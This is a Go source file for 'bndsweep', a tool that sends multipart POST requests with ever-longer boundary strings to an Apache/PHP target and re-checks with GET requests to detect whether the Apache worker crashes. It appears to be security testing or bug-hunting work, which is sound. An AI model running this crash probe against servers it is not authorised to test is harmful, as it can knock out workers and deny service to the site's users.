// Command bndsweep probes the multipart boundary length on the Apache/PHP target.
// A long boundary answers 400 and can drop the connection, so each size is tested
// on its own connection and checked again with a fresh plain GET: a second failure
// means the Apache worker died rather than the request being rejected.
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net"
	"strconv"
	"strings"
	"time"
)

var (
	host   = flag.String("host", "", "host:port")
	from   = flag.Int("from", 60, "first boundary length")
	to     = flag.Int("to", 60000, "last boundary length")
	step   = flag.Int("step", 1021, "boundary length step")
	filler = flag.String("pad", "b", "boundary filler character")
)

func dial() (net.Conn, *bufio.Reader, error) {
	c, err := tls.Dial("tcp", *host, &tls.Config{ServerName: strings.SplitN(*host, ":", 2)[0]})
	if err != nil {
		return nil, nil, err
	}
	return c, bufio.NewReader(c), nil
}

func round(c net.Conn, r *bufio.Reader, msg string) (string, int, error) {
	if _, err := io.WriteString(c, msg); err != nil {
		return "write-err", 0, err
	}
	_ = c.SetReadDeadline(time.Now().Add(20 * time.Second))
	line, err := r.ReadString('\n')
	if err != nil {
		return "eof", 0, err
	}
	fields := strings.Fields(line)
	status := "eof"
	if len(fields) >= 2 {
		status = fields[1]
	}
	length := -1
	for {
		h, err := r.ReadString('\n')
		if err != nil {
			return status, 0, err
		}
		if h == "\r\n" || h == "\n" {
			break
		}
		if k, v, ok := strings.Cut(strings.TrimRight(h, "\r\n"), ":"); ok && strings.EqualFold(strings.TrimSpace(k), "Content-Length") {
			length, _ = strconv.Atoi(strings.TrimSpace(v))
		}
	}
	if length < 0 {
		return status, 0, nil
	}
	buf := make([]byte, length)
	n, err := io.ReadFull(r, buf)
	return status, n, err
}

func multipart(bnd string) string {
	body := "--" + bnd + "\r\nContent-Disposition: form-data; name=\"f\"; filename=\"f.txt\"\r\nContent-Type: text/plain\r\n\r\nDATA\r\n--" + bnd + "--\r\n"
	return "POST /index.php HTTP/1.1\r\nHost: " + *host + "\r\nUser-Agent: bndsweep/1.0\r\nAccept: */*\r\nContent-Type: multipart/form-data; boundary=" + bnd + "\r\nContent-Length: " + strconv.Itoa(len(body)) + "\r\nConnection: keep-alive\r\n\r\n" + body
}

func plainGet() string {
	return "GET /index.php HTTP/1.1\r\nHost: " + *host + "\r\nUser-Agent: bndsweep/1.0\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n"
}

func main() {
	flag.Parse()
	if *host == "" {
		fmt.Println("bndsweep: -host is required")
		return
	}
	for n := *from; n <= *to; n += *step {
		bnd := strings.Repeat(*filler, n)
		c, r, err := dial()
		if err != nil {
			fmt.Printf("%-6d dial %v\n", n, err)
			continue
		}
		st1, l1, e1 := round(c, r, multipart(bnd))
		st2, l2, e2 := round(c, r, plainGet())
		note := ""
		if e1 != nil {
			note += " prod-err:" + e1.Error()
		}
		if e2 != nil {
			note += " cons-err:" + e2.Error()
		}
		// A fresh connection checks whether the worker survived.
		retry := ""
		if st2 != "200" || e2 != nil {
			c2, r2, err := dial()
			if err != nil {
				retry = " recheck-dial:" + err.Error()
			} else {
				st3, l3, e3 := round(c2, r2, plainGet())
				retry = fmt.Sprintf(" recheck:%s/%d/%v", st3, l3, e3)
				c2.Close()
			}
		}
		if st1 != "200" || l1 != 3431 || st2 != "200" || l2 != 3431 || e1 != nil || e2 != nil || note != "" || retry != "" {
			fmt.Printf("%-6d prod %s %d | cons %s %d%s%s\n", n, st1, l1, st2, l2, note, retry)
		}
		c.Close()
	}
}
